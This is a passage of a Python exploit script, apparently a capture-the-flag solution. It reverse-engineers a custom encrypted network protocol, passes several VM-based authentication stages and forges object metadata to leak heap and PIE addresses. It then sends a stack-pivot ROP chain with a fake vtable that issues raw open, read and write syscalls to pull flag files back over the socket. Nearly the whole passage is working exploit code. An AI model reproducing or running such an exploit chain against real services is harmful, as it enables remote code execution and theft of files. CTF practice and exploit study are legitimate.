DZ/wAAx/8AAKn/AACn/wAAj/8AAIv/AACF/wAAf/8AAHH/AABl/wAAW/8AAE3/AABJ/wAAL/8AAJR5iagDcLo93STP6w23hKpI9ZY4H/poeDtdYNCdAtwL8IehoNtUnCfhuzdDMy8rburGEVFiIHQ1Tcln0X5/2az5F3fSsk/BCuzlk4BcWVWQD4Gz9BB1R/IT99o5lU4yYfEsDoJARS7XfD5CKZEAmryfIl/FwJIbS1hlhlJ9RMQBI+3VPM22tW8E4xTne3MdohIGeknpGGNkwrGD4L7I/nbTjCEJ7rBrTEFaj66FpB4W1q39y6nor0rmv7jMaTZyjZf2JjSlbFDvOkYxBwiLoz/7pjD82C2Zpxolq5jiKnEFGd8MmxWI/1Oeyork87TeW/jUZhy9al5tjii5x8NWV84k09nIeY1k0wk2A/c31E/bo1ILqGcTHy5vvj7b7ffiNrSot1iA61W9Vkgu/YTqnotQPG50ilThnANGO6MeNm2ba8QZQxo2C16xt/fCFat31/E7J6/oMO6Co4nTSlTKGzyDJOrWJV/JimU33RrsfQTERE/Ln82q7YABYqGCYDFkdw==")

def make_mem():
    m=bytearray(0x8000); m[:len(CODE)]=CODE; return m

def be64(x): return struct.pack('>Q',x)
def be32(x): return struct.pack('>I',x)
def be16(x): return struct.pack('>H',x)

def modinv(a,m): return pow(a%m,-1,m)
def solve_mod(M,T,m):
    # Gaussian elimination mod prime m
    n=len(T); A=[[M[i][j]%m for j in range(n)]+[T[i]%m] for i in range(n)]
    for col in range(n):
        piv=next(r for r in range(col,n) if A[r][col]%m)
        A[col],A[piv]=A[piv],A[col]
        inv=modinv(A[col][col],m)
        A[col]=[(v*inv)%m for v in A[col]]
        for r in range(n):
            if r!=col and A[r][col]%m:
                f=A[r][col]
                A[r]=[(A[r][c]-f*A[col][c])%m for c in range(n+1)]
    return [A[i][n] for i in range(n)]

class Exploit:
    def __init__(self,port=18082,host='127.0.0.1',use_ssl=False):
        raw=socket.create_connection((host,port))
        if use_ssl:
            ctx=ssl._create_unverified_context()
            self.s=ctx.wrap_socket(raw,server_hostname=host)
        else:
            self.s=raw
        self.nonce=self.recvn(12)
        self.v49=int.from_bytes(self.nonce[:4],'big')
        self.v50=int.from_bytes(self.nonce[4:12],'big')
    def recvn(self,n):
        b=b''
        while len(b)<n:
            r=self.s.recv(n-len(b))
            if not r: raise EOFError('closed %d/%d'%(len(b),n))
            b+=r
        return b
    def send_enc(self, opcode, stage, pay):
        # computes v37 & encrypts
        v36=sub_657f0(self.buf176, self.state208, self.v50, self.v49)
        v37=sub_65860(v36, self.state208, self.v50, opcode, len(pay), stage, self.v49)
        buf=ctypes.create_string_buffer(pay,len(pay))
        sub_65bf0(buf, len(pay), v37, self.state208, stage, self.v49)
        enc=bytes(buf.raw[:len(pay)])
        h=self.nonce[:4]+b'\x00\x01'+be16(opcode)+be32(len(pay))
        crc0=crc(h+enc) ^ (sub_65cc0(v37,opcode,len(pay),stage,self.v49,self.state208)&0xffffffff)
        self.s.sendall(h+be32(crc0)+enc)
        return v37
    def stage0(self):
        h=self.nonce[:4]+b'\x00\x01'+be16(1)+be32(0)
        self.s.sendall(h+be32(crc(h)))
        r=self.recvn(40)
        self.R=r[:32]; V=r[32:]
        st176=b''.join(self.R[i:i+8][::-1] for i in range(0,32,8))
        self.buf176=ctypes.create_string_buffer(st176,32)
        self.state208=int.from_bytes(V,'big')
        assert sub_65700(self.buf176,self.v50,self.v49)==self.state208
    def stage1(self, v10=0x1122334455667788):
        v12=(self.v50 ^ ((self.v49 & 0xffffffff)<<32)) & ((1<<64)-1)
        v11=sub_65780(self.buf176,self.state208,v12,v10,1,0x53325F415554485F)
        pay=be64(v10)+be64(v11)
        self.send_enc(2,1,pay)
        enc=self.recvn(40)
        key=sub_658f0(self.buf176,self.state208,v10,self.v50,self.v49)
        buf=ctypes.create_string_buffer(enc,40)
        sub_65bf0(buf,40,key,self.state208,1,self.v49)
        dec=bytes(buf.raw[:40])
        self.v10=v10
        self.state232=int.from_bytes(dec[0:8],'big')
        self.state240=int.from_bytes(dec[8:16],'big')
        self.state256=int.from_bytes(dec[16:24],'big')
        self.state372=int.from_bytes(dec[24:26],'big')
        self.state374=int.from_bytes(dec[26:28],'big')
        self.state376=int.from_bytes(dec[28:30],'big')
        self.state378=int.from_bytes(dec[30:32],'big')
        self.state368=int.from_bytes(dec[32:34],'big')
        self.state380=int.from_bytes(dec[34:36],'big')
        self.state248=sub_65970(self.state232,self.state240)
        self.state264=sub_65a60(self.state248,self.state256,self.state208,self.v49,self.v50)
        # state344 from sub_66AE0 mode4 in handler; need compute for later op6/17? we may compute later
    def build_mode2(self, guesses=(0,0,0,0), v14lo=0, v14hi=0):
        d=[0]*32
        d[0:4]=guesses
        def setq(idx,val):
            d[2*idx]=val&0xffffffff; d[2*idx+1]=(val>>32)&0xffffffff
        setq(2,self.state232); setq(3,self.state240); setq(4,self.state248); setq(5,self.state256)
        setq(6,self.v10); setq(7,self.state208); setq(8,self.v50)
        d[18]=self.v49&0xffffffff; d[19]=self.state368
        d[20]=self.state372; d[21]=self.state374
        d[22]=self.state376; d[23]=self.state378
        d[24]=self.state380; d[25]=v14lo; d[26]=v14hi
        return b''.join(struct.pack('<I',x) for x in d)
    def solve_mode2(self):
        # 1) get matrix at pc 0x2c0
        inp=self.build_mode2()
        mem=make_mem(); captured={}
        def hk(mem,x,pc,steps):
            sp=x[2]
            captured['M']=[[struct.unpack_from('<I',mem,sp+0x38+16*i+4*j)[0] for j in range(4)] for i in range(4)]
        ok,out,mem,x,steps=run_vm(mem,0,2,inp,hooks={0x2c0:hk})
        M=captured['M']; m=self.state368
        T=[self.state372,self.state374,self.state376,self.state378]
        g=solve_mod(M,T,m)
        assert all(0<=v<m and v<65536 for v in g), (g,m)
        # 2) get v14lo
        inp=self.build_mode2(g,0,0); cap={}
        def hk53(mem,x,pc,steps):
            if 'vlo' not in cap: cap['vlo']=x[13]
        ok,out,mem,x,steps=run_vm(make_mem(),0,2,inp,hooks={0x53c:hk53})
        vlo=cap['vlo']
        inp=self.build_mode2(g,vlo,0); cap2={}
        def hk5e(mem,x,pc,steps): cap2['vhi']=x[11]
        ok,out,mem,x,steps=run_vm(make_mem(),0,2,inp,hooks={0x5e0:hk5e})
        vhi=cap2['vhi']
        inp=self.build_mode2(g,vlo,vhi)
        ok,out,mem,x,steps=run_vm(make_mem(),0,2,inp)
        print('mode2 solved',list(map(hex,g)),hex((vhi<<32)|vlo),'status',hex(x[10]),'out',out[:16].hex())
        return g,(vhi<<32)|vlo
    def build_mode3(self, v9, v10):
        d=[0]*32
        d[0:4]=self.guesses
        def setq(idx,val):
            d[2*idx]=val&0xffffffff; d[2*idx+1]=(val>>32)&0xffffffff
        setq(2,self.state232); setq(3,self.state240); setq(4,self.state248); setq(5,self.state256)
        setq(6,self.v10); setq(7,self.state208); setq(8,self.v50)
        d[18]=self.v49&0xffffffff; d[19]=0
        d[24]=0; d[25]=v9&0xffffffff; d[26]=(v9>>32)&0xffffffff
        d[27]=v10&0xffffffff; d[28]=(v10>>32)&0xffffffff
        return b''.join(struct.pack('<I',x) for x in d)
    def stage2(self):
        g,v14=self.solve_mode2()
        pay=b''.join(be16(x) for x in g)+be64(v14)
        self.send_enc(3,2,pay)
        resp=self.recvn(8)
        print('stage2 resp',resp.hex())
        # state updates in handler
        self.state352=struct.pack('<4I',*g)
        self.state336=((g[0]<<48)|(g[1]<<32)|(g[2]<<16)|g[3])
        self.guesses=g; self.v14=v14
        return resp

    def solve_mode3(self):
        cap={}
        inp=self.build_mode3(0,0)
        run_vm(make_mem(),0,3,inp,hooks={0x730:lambda m,x,pc,st: cap.setdefault('L',x[12])})
        v9=cap['L']
        inp=self.build_mode3(v9,0)
        run_vm(make_mem(),0,3,inp,hooks={0x820:lambda m,x,pc,st: cap.setdefault('H',x[13])})
        v9|=cap['H']<<32
        inp=self.build_mode3(v9,0)
        run_vm(make_mem(),0,3,inp,hooks={0x868:lambda m,x,pc,st: cap.setdefault('M',x[15])})
        v10=cap['M']
        inp=self.build_mode3(v9,v10)
        run_vm(make_mem(),0,3,inp,hooks={0x8b4:lambda m,x,pc,st: cap.setdefault('N',x[14])})
        v10|=cap['N']<<32
        inp=self.build_mode3(v9,v10)
        ok,out,mem,x,steps=run_vm(make_mem(),0,3,inp)
        assert ok and x[10]==1,(ok,x[10],v9,v10)
        print('mode3 solved',hex(v9),hex(v10),'out',out[:16].hex())
        return v9,v10
    def stage3(self):
        v9,v10=self.solve_mode3()
        self.send_enc(4,3,be64(v9)+be64(v10))
        resp=self.recvn(8)
        self.stage3_resp=resp
        self.rec_seq=1; self.stage=4
        print('stage3 resp',resp.hex())
        return resp

# ================= Record layer =================
be16=be16; be32=be32; be64=be64
class Exp2:
    def __init__(self,port=18082,host='127.0.0.1',use_ssl=False):
        self.e=Exploit(port,host=host,use_ssl=use_ssl)
        self.e.stage0(); self.e.stage1(); self.e.stage2(); self.e.stage3()
        self.v49=self.e.v49; self.v50=self.e.v50
        self.v53=self.e.state248 & ((1<<64)-1)
        self.v54=self.e.state256 & ((1<<64)-1)
        self.v55=self.e.state264 & ((1<<64)-1)
        self.seq=1
        self.state152=0
        # fake state for token computation
        self.sbuf=ctypes.create_string_buffer(0x180)
    def fix_state(self):
        def wq(off,v): struct.pack_into('<Q',self.sbuf,off,v & ((1<<64)-1))
        def wd(off,v): struct.pack_into('<I',self.sbuf,off,v & 0xffffffff)
        wq(0xf8,self.v53); wq(0x108,self.v55); wd(0xa0,self.v49)
        wq(0xa8,self.v50); wd(0x110,self.seq)
    def prf_token(self,const):
        self.fix_state()
        return sub_66110(self.sbuf,const)
    def find_header(self, op):
        # compute v9 PRF as sub_65f30 does
        buf=ctypes.create_string_buffer(64)
        vals=[self.v55,self.v53,self.v54,self.seq,self.v49,self.v50,0x5045524D56375F5F,0]
        for i,v in enumerate(vals): struct.pack_into('<Q',buf,8*i,v)
        v9=sub_80640(3,buf,self.seq)
        primes=[1,3,7,9,11,13,17,19]
        v10=primes[(v9>>16)&7]
        # compute multiplier v15
        def cond(ecx):
            x=((((ecx & 0xffffffff)*0xcccccccd)&0xffffffff)+0x33333333)&0xffffffff
            return ((x>>2)|((x&3)<<30)) & 0xffffffff > 0x0ccccccc
        c=v10; v15=1
        while cond(c):
            v15+=1; c=(c+v10)&0xffffffff
            if v15==20:
                v15=None; break
        v13=(v9>>32)&0xffffffff
        low16=v9&0xffff
        for ecx in range(1,21):
            base=((ecx + 20*(v13//20) + 19 - v13)&0xffffffff)%20
            if v15 is None:
                out=base+1
            else:
                out=(base*v15)%20+1
            if out==op:
                h=(low16+ecx)&0xffff
                return h
        raise Exception('no header for op %d v9=%x v10=%d'%(op,v9,v10))
    def send_record(self, op, payload, resp_len=4):
        h=self.find_header(op)
        n=len(payload); total=n+8
        tag=sub_66430(self.v55,self.v53,self.v49,self.v50,op,n,self.seq)
        plain=be64(tag)+payload
        key=sub_65b60(self.v55,self.v53,self.v54,op,n,self.seq,self.v49,self.v50)
        mac=sub_65cc0(key,op,n,self.seq,self.v49,self.v53)&0xffffffff
        buf=ctypes.create_string_buffer(plain,total)
        sub_65bf0(buf,total,key,self.v53,self.seq,self.v49)
        enc=bytes(buf.raw[:total])
        hdr12=be32(self.v49)+be16(1)+be16(h)+be32(total)
        crcval=(crc(hdr12+enc)^mac)&0xffffffff
        self.e.s.sendall(hdr12+be32(crcval)+enc)
        resp=self.e.recvn(resp_len)
        # update chain
        self.v55=sub_65ae0(self.v55,self.v53,op,n,crc(payload),self.seq)
        self.seq+=1
        return resp
    def op2(self):
        t=self.prf_token(0x4F50454E5F505246)
        r=self.send_record(2,be32(t)); self.state324=t
        print('op2 token',hex(t),'resp',r.hex())
    def op13(self):
        t=self.prf_token(self.state324 ^ 0x4154544143485f31)
        r=self.send_record(13,be32(t)); self.state328=t
        print('op13 token',hex(t),'resp',r.hex())
    def op14(self,v9=1,v10=0):
        r=self.send_record(14,be32(v9)+be32(v10))
        self.state304=v9; self.state308=v10
        print('op14 resp',r.hex())
    def op3(self):
        r=self.send_record(3,b'')
        print('op3 resp',r.hex())
    def op4(self):
        r=self.send_record(4,b''); self.state152+=1
        print('op4 resp',r.hex())
    def make_batch(self,data):
        L=len(data)
        inner=be32(1)+be64(L)+be32(crc(data))+b'K'*16+data
        return inner
    def op5(self,data):
        block=self.make_batch(data)
        buf=ctypes.create_string_buffer(block,len(block))
        sub_664c0(buf,len(block),self.v55,self.v53,self.state152)
        obf=bytes(buf.raw[:len(block)])
        pay=be32(len(block))+obf
        self.send_record(5,pay,resp_len=0)
        print('op5 len',len(block),'sent')
    def op6(self):
        r=self.send_record(6,b'')
        print('op6 resp',r.hex())
    def op17(self):
        r=self.send_record(17,b'')
        print('op17 resp',r.hex())
        return int.from_bytes(r,'big')
    def op9(self):
        old_v55=self.v55; old_s152=self.state152
        r=self.send_record(9,b'',4)
        l=int.from_bytes(r,'big')
        data=bytearray(self.e.recvn(l))
        buf=ctypes.create_string_buffer(bytes(data),l)
        sub_66580(buf,l,old_v55,self.v53,old_s152)
        data=bytes(buf.raw[:l])
        print('op9 len',l,'first64',data[:64].hex())
        return data
    def op7(self):
        r=self.send_record(7,b'',4); print('op7 resp',r.hex()); return r
    def op5_raw(self,data):
        block=self.make_batch(data)
        buf=ctypes.create_string_buffer(block,len(block))
        sub_664c0(buf,len(block),self.v55,self.v53,self.state152)
        obf=bytes(buf.raw[:len(block)])
        pay=be32(len(block))+obf
        self.send_record(5,pay,resp_len=0)
    def forge_meta(self,data64,length):
        tag=sub_66660(self.v53)&((1<<64)-1)
        derived=sub_666d0(self.v53,tag)&0xffffffff
        tagb=struct.pack('<Q',tag)
        lenb=struct.pack('<I',length)
        chk=(sub_66740(self.v53,derived,tag)^crc(tagb)^crc(lenb))&0xffffffff
        meta=tagb+struct.pack('<I',chk)+lenb
        return data64+meta, tag, derived, chk

# ================= Final exploit =================
POP4           = 0x80d4c  # pop rdi; pop rsi; pop rdx; pop rax; ret
POP_RSI_RDX_RAX= 0x80d4d  # pop rsi; pop rdx; pop rax; ret
SYSCALL_RET    = 0x80d51  # syscall; ret
MOV_RSP_RSI    = 0x80d54  # mov rsp, rsi; ret
MOV_RSP_RDI10  = 0x80d58  # mov rsp, [rdi+0x10]; ret
XCHG_EDI_EAX   = 0x76bab  # cdq; xchg edi,eax; and eax,0x7fffffff; ret
BSS_OFF        = 0xcd200
VTABLE_OFF     = 0xcd020

def build_record_bytes(e, op, payload):
    h=e.find_header(op)
    n=len(payload); total=n+8
    tag=sub_66430(e.v55,e.v53,e.v49,e.v50,op,n,e.seq)
    plain=be64(tag)+payload
    key=sub_65b60(e.v55,e.v53,e.v54,op,n,e.seq,e.v49,e.v50)
    mac=sub_65cc0(key,op,n,e.seq,e.v49,e.v53)&0xffffffff
    buf=ctypes.create_string_buffer(plain,total)
    sub_65bf0(buf,total,key,e.v53,e.seq,e.v49)
    enc=bytes(buf.raw[:total])
    hdr12=be32(e.v49)+be16(1)+be16(h)+be32(total)
    crcval=(crc(hdr12+enc)^mac)&0xffffffff
    return hdr12+be32(crcval)+enc

def exploit(host, port, paths=('/flag','/flag.txt','/home/ctf/flag'), quiet=False, use_ssl=False):
    e=Exp2(port, host=host, use_ssl=use_ssl)
    e.quiet=quiet
    e.op2(); e.op13(); e.op14(1,0); e.op3()
    for _ in range(2):
        e.op4(); e.op5(b'hello-walrus\x00\x00\x00\x00'); e.op6(); e.op17()
    # Reach phase 5; push current object into history, then forge len=0x1000 & leak object
    e.op7()
    e.op4()
    data, tag, derived, chk = e.forge_meta(b'A'*64, 0x1000)
    e.op5_raw(data)
    e.op6()
    leak=e.op9()
    obj_addr=struct.unpack_from('<Q',leak,0x50)[0]
    vtable=struct.unpack_from('<Q',leak,0x58)[0]
    sockfd=struct.unpack_from('<I',leak,0x64)[0]
    pie=vtable-VTABLE_OFF
    if not quiet:
        print('[+] leak: obj=%#x pie=%#x sockfd=%d'%(obj_addr,pie,sockfd))
    assert pie & 0xfff == 0 and obj_addr & 0xf == 0
    bss=pie+BSS_OFF
    # Stage 1 (fits in object+8..0x3f): read(4, bss, 0x400), then pivot rsp=bss
    chain1=[pie+POP4, sockfd, bss, 0x400, 0, pie+SYSCALL_RET, pie+MOV_RSP_RSI]
    data64=struct.pack('<Q',pie+MOV_RSP_RDI10)+b''.join(struct.pack('<Q',x) for x in chain1)
    # Reuse object tag/derived; choose length field 0x80 and recompute checksum
    tagbytes=leak[0x40:0x48]
    tag_val=struct.unpack('<Q',tagbytes)[0]
    derived_val=struct.unpack_from('<I',leak,0x6c)[0]
    lenb=struct.pack('<I',0x80)
    chk2=(sub_66740(e.v53,derived_val,tag_val)^crc(tagbytes)^crc(lenb))&0xffffffff
    # +0x50: pivot target = obj+8; +0x58: fake vtable = obj (so *(obj)=pivot gadget)
    payload_obj=(data64+tagbytes+struct.pack('<I',chk2)+lenb+
                 struct.pack('<Q',obj_addr+8)+struct.pack('<Q',obj_addr))
    assert len(payload_obj)==96
    # Stage 2 in BSS: try 3 paths with raw open/read/write syscalls, then exit
    assert len(paths)<=3
    bss_buf=bss+0x300
    q=[]
    for i,p in enumerate(paths):
        paddr=bss+0x1c0+i*0x20
        q += [pie+POP4, paddr, 0, 0, 2, pie+SYSCALL_RET]              # open(path,0,0)
        q += [pie+XCHG_EDI_EAX]                                        # edi=fd
        q += [pie+POP_RSI_RDX_RAX, bss_buf, 0x100, 0, pie+SYSCALL_RET] # read(fd,buf,0x100)
        q += [pie+POP4, sockfd, bss_buf, 0x100, 1, pie+SYSCALL_RET]    # write(sock,buf,0x100)
    q += [pie+POP4, 0, 0, 0, 60, pie+SYSCALL_RET]                      # exit(0)
    stage2=bytearray(0x400)
    for i,v in enumerate(q): struct.pack_into('<Q',stage2,8*i,v)
    for i,p in enumerate(paths):
        pb=p if isinstance(p,bytes) else p.encode()
        off=0x1c0+i*0x20
        assert len(pb)<0x20
        stage2[off:off+len(pb)+1]=pb+b'\x00'
    # Trigger final commit -> fake vtable -> stage1 ROP. Send record+stage2 in one write.
    e.op4(); e.op5_raw(payload_obj)
    rec=build_record_bytes(e,6,b'')
    e.e.s.sendall(rec+bytes(stage2))
    out=b''
    e.e.s.settimeout(3.0)
    try:
        while True:
            r=e.e.s.recv(4096)
            if not r: break
            out+=r
    except socket.timeout:
        pass
    return out

def main():
    args=[a for a in sys.argv[1:] if a!='--ssl']
    use_ssl=('--ssl' in sys.argv[1:])
    host='127.0.0.1'; port=18082
    paths=('/tmp/flagtest','/flag','/flag.txt')
    if len(args)>=2:
        host=args[0]; port=int(args[1])
        paths=('/flag','/flag.txt','/home/ctf/flag')
    if len(args)>=3:
        paths=tuple(args[2].split(','))[:3]
    out=exploit(host,port,paths,use_ssl=use_ssl)
    chunks=[c for c in out.split(b'\x00') if c.strip()]
    print('[+] raw output len=%d'%len(out))
    if chunks:
        for c in chunks:
            try: print(c.decode('latin1'))
            except Exception: print(repr(c))
    else:
        print('[-] no non-zero output (flag path may be wrong)')

if __name__=='__main__':
    main()

```
